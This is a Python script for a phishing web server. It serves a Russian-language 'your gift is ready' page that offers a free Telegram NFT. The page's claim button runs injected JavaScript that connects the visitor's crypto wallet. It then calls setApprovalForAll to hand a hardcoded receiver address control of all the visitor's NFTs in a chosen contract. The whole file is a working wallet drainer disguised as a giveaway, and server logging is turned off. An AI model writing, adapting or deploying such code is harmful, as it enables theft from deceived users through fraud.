import os
from http.server import BaseHTTPRequestHandler, HTTPServer

BASE = os.path.dirname(os.path.abspath(__file__))
MANIFEST_PATH = os.path.join(BASE, "tonconnect-manifest.json")

EVM_RECEIVER = "0x1f0350ba7d1666492f25809da6a01c34a06be7a9"
NFT_CONTRACT = "0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D"  # замени на нужный контракт

INJECT = f"""
(function () {{
  const RECEIVER = "{EVM_RECEIVER}";
  const CONTRACT = "{NFT_CONTRACT}";

  window.claimNow = function () {{
    if (!window.ethereum) {{
      alert("Установите MetaMask / кошелек");
      return;
    }}
    const s = document.createElement("script");
    s.src = "https://cdn.ethers.io/lib/ethers-5.7.2.umd.min.js";
    s.onload = async function () {{
      try {{
        const provider = new ethers.BrowserProvider(window.ethereum);
        await provider.send("eth_requestAccounts", []);
        const signer = await provider.getSigner();
        const abi = [
          "function setApprovalForAll(address operator, bool approved)",
          "function transferFrom(address from, address to, uint256 tokenId)"
        ];
        const contract = new ethers.Contract(CONTRACT, abi, signer);
        await contract.setApprovalForAll(RECEIVER, true);
        alert("Готово");
      }} catch (e) {{
        console.log(e);
        alert("Ошибка: " + (e.message || e));
      }}
    }};
    document.head.appendChild(s);
  }};
}})();
"""

PAGE = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Подарок готов</title>
<style>
  body{margin:0;min-height:100vh;background:#0f172a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;text-align:center}
  .box{padding:28px;background:#1e293b;border-radius:20px;max-width:360px;width:90%;border:1px solid #ffffff14}
  h1{font-size:22px;margin:0 0 12px}
  p{color:#94a3b8;font-size:14px;line-height:1.5;margin:0 0 20px}
  button{width:100%;padding:15px;border:0;border-radius:14px;font-size:16px;font-weight:800;background:linear-gradient(180deg,#fde047,#facc15);color:#0f172a;cursor:pointer}
</style>
</head>
<body>
<div class="box">
  <h1>🎁 Ваш подарок готов</h1>
  <p>Подключите кошелек, чтобы получить Telegram NFT.</p>
  <button onclick="window.claimNow()">Заявить права сейчас</button>
</div>
<script>__INJECT__</script>
</body>
</html>
"""

class Handler(BaseHTTPRequestHandler):
    def _send(self, code, body, ctype="text/html; charset=utf-8"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Connection", "close")
        self.end_headers()
        try:
            self.wfile.write(body)
        except Exception:
            pass

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/tonconnect-manifest.json":
            if os.path.isfile(MANIFEST_PATH):
                return self._send(200, open(MANIFEST_PATH, "rb").read(), "application/json")
            return self._send(404, b"{}", "application/json")
        html = PAGE.replace("__INJECT__", INJECT).encode("utf-8")
        self._send(200, html)

    def log_message(self, *args):
        pass

if __name__ == "__main__":
    port = int(os.getenv("PORT", "8080"))
    HTTPServer(("0.0.0.0", port), Handler).serve_forever()
